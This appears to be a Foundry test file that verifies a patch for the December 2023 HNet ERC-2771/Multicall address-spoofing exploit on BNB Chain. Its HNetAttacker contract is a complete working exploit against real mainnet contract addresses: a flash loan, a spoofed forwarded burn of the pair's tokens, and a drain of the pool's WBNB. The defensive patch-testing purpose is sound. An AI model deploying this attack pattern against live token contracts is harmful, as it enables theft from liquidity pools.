// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the HNet (Dec 2023) ERC-2771 + Multicall address spoofing.
//
// The fix (patch/fix.diff) is thirdweb's "Patch extension/Multicall" change (#588):
// when multicall() is reached through a trusted forwarder (msg.sender != _msgSender()),
// every sub-call is delegatecalled with the verified _msgSender() appended, so the
// sub-call's trailing 20 bytes are the signer again instead of caller-chosen bytes.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain TokenERC20 implementation's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. HNet (0x256D…5BBc) is an EIP-1167 clone that
// delegatecalls the implementation 0xae5b…438d, so the implementation is etched.
//
// Run offline: _shared/run_poc.sh 2023-12-HNet_exp --match-path test/HNet_patch.sol -vv

interface IDPPAdvancedP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPairP {
    function sync() external;
}

interface IForwarderP {
    struct ForwardRequest {
        address from;
        address to;
        uint256 value;
        uint256 gas;
        uint256 nonce;
        bytes data;
    }

    function getNonce(address from) external view returns (uint256);
    function execute(ForwardRequest memory req, bytes memory signature) external payable returns (bool, bytes memory);
}

interface IHNetP is IERC20 {
    function burn(uint256 amount) external;
    function multicall(bytes[] memory data) external returns (bytes[] memory results);
}

IHNetP constant HNET = IHNetP(0x256D3BC542Ff4eDb5959b584Cc98741d28165BBc);
IForwarderP constant FORWARDER = IForwarderP(0x7C4717039B89d5859c4Fbb85EDB19A6E2ce61171);
address constant PAIR = 0x7E3F53Af12B2C84c35700BE68Cd316518546ca34;
IERC20 constant WBNB_P = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
IDPPAdvancedP constant DODO_P = IDPPAdvancedP(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);

/// The attack from test/HNet_exp.sol (as replayed by test/2023-12-HNet.sol), moved into its
/// own contract so it can run against both versions: same request, same signature (key
/// 0xA11CE over nonce 0 and amountToBurn = pair balance - 1 after the buy).
contract HNetAttacker {
    address constant SIGNER = 0xe05fcC23807536bEe418f142D19fa0d21BB0cfF7; // vm.addr(0xA11CE)
    bytes32 constant SIG_R = 0x798a31c1d64d43a8869ab3a576c975491f3485b89048f62bb94f2a46687611c6;
    bytes32 constant SIG_S = 0x5e0f5259426c30516637ed1480b507e5211a186414e0751696c80425718cff8a;
    uint8 constant SIG_V = 0x1b;

    function run() external {
        HNET.approve(address(ROUTER), type(uint256).max);
        WBNB_P.approve(address(ROUTER), type(uint256).max);
        DODO_P.flashLoan(0.1 * 1e18, 0, address(this), new bytes(1));
        WBNB_P.transfer(msg.sender, WBNB_P.balanceOf(address(this)));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        require(msg.sender == address(DODO_P), "Fail");
        _swap(address(WBNB_P), address(HNET), 0.1 * 1e18);

        uint256 amountToBurn = HNET.balanceOf(PAIR) - 1;
        bytes[] memory datas = new bytes[](1);
        datas[0] = abi.encodePacked(IHNetP.burn.selector, amountToBurn, PAIR);
        bytes memory dataMulti = abi.encodeWithSelector(IHNetP.multicall.selector, datas);

        IForwarderP.ForwardRequest memory req = IForwarderP.ForwardRequest({
            from: SIGNER,
            to: address(HNET),
            value: 0,
            gas: 5e6,
            nonce: FORWARDER.getNonce(SIGNER),
            data: dataMulti
        });
        FORWARDER.execute(req, abi.encodePacked(SIG_R, SIG_S, SIG_V));
        IPairP(PAIR).sync();
        _swap(address(HNET), address(WBNB_P), HNET.balanceOf(address(this)));

        WBNB_P.transfer(address(DODO_P), 0.1 * 1e18);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract HNetPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xae5be6d490c47c7417e91b7911d3a0ce3553438d.hex";
    address constant IMPLEMENTATION = 0xaE5be6d490C47c7417e91B7911d3A0Ce3553438d;
    bytes32 constant TYPEHASH =
        keccak256("ForwardRequest(address from,address to,uint256 value,uint256 gas,uint256 nonce,bytes data)");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 34_141_220 - 1);
        vm.label(address(HNET), "HNet");
        vm.label(IMPLEMENTATION, "TokenERC20 implementation");
        vm.label(PAIR, "HNet/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(IMPLEMENTATION, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (HNetAttacker) {
        return new HNetAttacker{salt: bytes32(uint256(0x4e7))}();
    }

    /// Control: on the original code the forwarded multicall burns the pair's HNet and the
    /// sellback drains its WBNB.
    function test_vulnerable_spoofedBurnDrainsPool() public {
        uint256 pairWbnbBefore = WBNB_P.balanceOf(PAIR);
        uint256 supplyBefore = HNET.totalSupply();
        HNetAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = WBNB_P.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB lost", pairWbnbBefore - WBNB_P.balanceOf(PAIR), 18);
        emit log_named_uint("vulnerable: HNet burned (wei)", supplyBefore - HNET.totalSupply());
        assertGt(profit, 4.2 ether, "vulnerable pair should be drained");
        assertGt(supplyBefore - HNET.totalSupply(), 1e31, "pair's HNet burned");
    }

    /// The patched token: the same forwarded burn targets the signer, who holds no HNet,
    /// so it reverts and the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB_P.balanceOf(PAIR);
        uint256 pairHnetBefore = HNET.balanceOf(PAIR);
        uint256 supplyBefore = HNET.totalSupply();
        HNetAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("ERC20: burn amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: pair WBNB", WBNB_P.balanceOf(PAIR), 18);
        emit log_named_uint("patched: pair HNet (wei)", HNET.balanceOf(PAIR));
        assertEq(WBNB_P.balanceOf(PAIR), pairWbnbBefore, "pair WBNB unchanged");
        assertEq(HNET.balanceOf(PAIR), pairHnetBefore, "pair HNet unchanged");
        assertEq(HNET.totalSupply(), supplyBefore, "no HNet burned");
        assertEq(WBNB_P.balanceOf(address(this)), 0, "attacker gets nothing");
    }

    /// A real meta-transaction still works: a signer's forwarded multicall transfers and
    /// burns the signer's own tokens, even with a spoofed address appended to a sub-call.
    function test_patched_forwardedMulticallActsForSigner() public {
        _applyPatch();
        (address user, uint256 key) = makeAddrAndKey("user");
        address bob = makeAddr("bob");
        _buyHnet(user, 0.01 ether);
        uint256 userBal = HNET.balanceOf(user);
        uint256 pairHnet = HNET.balanceOf(PAIR);
        uint256 supplyBefore = HNET.totalSupply();
        uint256 sent = userBal / 4;
        uint256 burned = userBal / 8;
        assertGt(burned, 0, "user bought HNet");

        bytes[] memory calls = new bytes[](2);
        calls[0] = abi.encodeWithSelector(IERC20.transfer.selector, bob, sent);
        // The attack's trick: a sub-call whose last 20 bytes name the pair.
        calls[1] = abi.encodePacked(IHNetP.burn.selector, burned, PAIR);
        IForwarderP.ForwardRequest memory req = IForwarderP.ForwardRequest({
            from: user,
            to: address(HNET),
            value: 0,
            gas: 1e6,
            nonce: FORWARDER.getNonce(user),
            data: abi.encodeWithSelector(IHNetP.multicall.selector, calls)
        });
        FORWARDER.execute(req, _sign(key, req));

        assertEq(HNET.balanceOf(bob), sent, "bob received the forwarded transfer");
        assertEq(HNET.balanceOf(user), userBal - sent - burned, "transfer and burn came out of the signer");
        assertEq(HNET.balanceOf(PAIR), pairHnet, "pair untouched");
        assertEq(HNET.totalSupply(), supplyBefore - burned, "burn came from the signer");
    }

    /// Direct (non-forwarded) multicall is unchanged.
    function test_patched_directMulticallStillWorks() public {
        _applyPatch();
        address user = makeAddr("user2");
        address bob = makeAddr("bob2");
        _buyHnet(user, 0.01 ether);
        uint256 userBal = HNET.balanceOf(user);

        bytes[] memory calls = new bytes[](2);
        calls[0] = abi.encodeWithSelector(IERC20.transfer.selector, bob, userBal / 2);
        calls[1] = abi.encodeWithSelector(IERC20.approve.selector, bob, 7e18);
        vm.prank(user);
        HNET.multicall(calls);

        assertEq(HNET.balanceOf(bob), userBal / 2);
        assertEq(HNET.balanceOf(user), userBal - userBal / 2);
        assertEq(HNET.allowance(user, bob), 7e18);
    }

    function _buyHnet(address who, uint256 wbnbIn) internal {
        deal(address(WBNB_P), who, wbnbIn);
        vm.startPrank(who);
        WBNB_P.approve(address(ROUTER), wbnbIn);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_P);
        path[1] = address(HNET);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wbnbIn, 0, path, who, block.timestamp);
        vm.stopPrank();
    }

    function _sign(uint256 key, IForwarderP.ForwardRequest memory req) internal view returns (bytes memory) {
        bytes32 domain = keccak256(
            abi.encode(
                keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
                keccak256("GSNv2 Forwarder"),
                keccak256("0.0.1"),
                block.chainid,
                address(FORWARDER)
            )
        );
        bytes32 structHash = keccak256(
            abi.encode(TYPEHASH, req.from, req.to, req.value, req.gas, req.nonce, keccak256(req.data))
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(key, keccak256(abi.encodePacked("\x19\x01", domain, structHash)));
        return abi.encodePacked(r, s, v);
    }
}
